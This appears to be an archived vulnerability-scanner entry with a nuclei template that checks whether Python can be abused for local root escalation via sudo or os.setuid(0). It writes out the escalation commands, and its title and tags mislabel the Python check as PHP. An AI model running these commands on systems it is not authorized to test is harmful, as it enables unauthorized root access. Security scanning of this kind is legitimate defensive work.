---
title: 'privesc-python: PHP - Privilege Escalation'
cve: ''
severity: 高危
type: ''
vendor: ''
product: privesc python
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-python.yaml
biupoc_url: https://poc.biu.life/ti/Q0-5R6t7IoQtGRo2ZOpokiSa76ApM32OzaGzym3fgAWgqSaDB-Lu0APE27BXij-Z98FaGUMxGDneNS_963_FekY
references:
- https://rastating.github.io/privilege-escalation-via-python-library-hijacking/
- https://medium.com/@klockw3rk/privilege-escalation-hijacking-python-library-2a0e92a45ca7
- https://forum.hackthebox.com/t/python-library-hijacking-linux-privilege-escalation/288336
- https://morgan-bin-bash.gitbook.io/linux-privilege-escalation/python-privilege-escalation
- https://www.exploit-db.com/exploits/33425
- https://hardsoftsecurity.es/index.php/2026/01/19/python-cache-poisoning-privesc-linux/
- https://medium.com/@rebaleos0/privilege-escalation-all-all-nopasswd-usr-bin-php-241a2c43e58d
- https://research.splunk.com/endpoint/4fc4c031-e5be-4cc0-8cf9-49f9f507bcb5/
---

# privesc-python: PHP - Privilege Escalation

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Q0-5R6t7IoQtGRo2ZOpokiSa76ApM32OzaGzym3fgAWgqSaDB-Lu0APE27BXij-Z98FaGUMxGDneNS_963_FekY) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：privesc python
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Python is a high-level, general-purpose programming language known for its readability and simplicity. It is widely used for web development, scientific computing, artificial intelligence, and system automation. Python's versatility, extensive standard library, and large community make it a popular choice for a wide range of applications.

## PoC

```yaml
id: privesc-python

info:
  name: PHP - Privilege Escalation
  author: daffainfo
  severity: high
  description: |
    Python is a high-level, general-purpose programming language known for its readability and simplicity. It is widely used for web development, scientific computing, artificial intelligence, and system automation. Python's versatility, extensive standard library, and large community make it a popular choice for a wide range of applications.
  reference:
    - https://gtfobins.github.io/gtfobins/python/
  metadata:
    verified: true
    max-request: 4
  tags: code,linux,php,privesc,local

self-contained: true
code:
  - engine:
      - sh
      - bash
    source: |
      whoami

  - engine:
      - sh
      - bash
    source: |
      python -c 'import os; os.system("whoami")'

  - engine:
      - sh
      - bash
    source: |
      sudo python -c 'import os; os.system("whoami")'

  - engine:
      - sh
      - bash
    source: |
      python -c 'import os; os.setuid(0); os.system("whoami")'

    matchers-condition: and
    matchers:
      - type: word
        part: code_1_response
        words:
          - "root"
        negative: true

      - type: dsl
        dsl:
          - 'contains(code_2_response, "root")'
          - 'contains(code_3_response, "root")'
          - 'contains(code_4_response, "root")'
        condition: or
# digest: 4b0a004830460221009d573c184e24737640e3535778e28ed55e29bed051507f2358779b8e8c5d912c022100f2fd6f437e9833ff598a60bd5ce205d6da5a4776c4189c74dddd982b7fc15249:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_privesc-python-php-privilege-escalation.yaml`](../../pocs/2025/2025_privesc-python-php-privilege-escalation.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-python.yaml
- https://rastating.github.io/privilege-escalation-via-python-library-hijacking/
- https://medium.com/@klockw3rk/privilege-escalation-hijacking-python-library-2a0e92a45ca7
- https://forum.hackthebox.com/t/python-library-hijacking-linux-privilege-escalation/288336
- https://morgan-bin-bash.gitbook.io/linux-privilege-escalation/python-privilege-escalation
- https://www.exploit-db.com/exploits/33425
- https://hardsoftsecurity.es/index.php/2026/01/19/python-cache-poisoning-privesc-linux/
- https://medium.com/@rebaleos0/privilege-escalation-all-all-nopasswd-usr-bin-php-241a2c43e58d
- https://research.splunk.com/endpoint/4fc4c031-e5be-4cc0-8cf9-49f9f507bcb5/
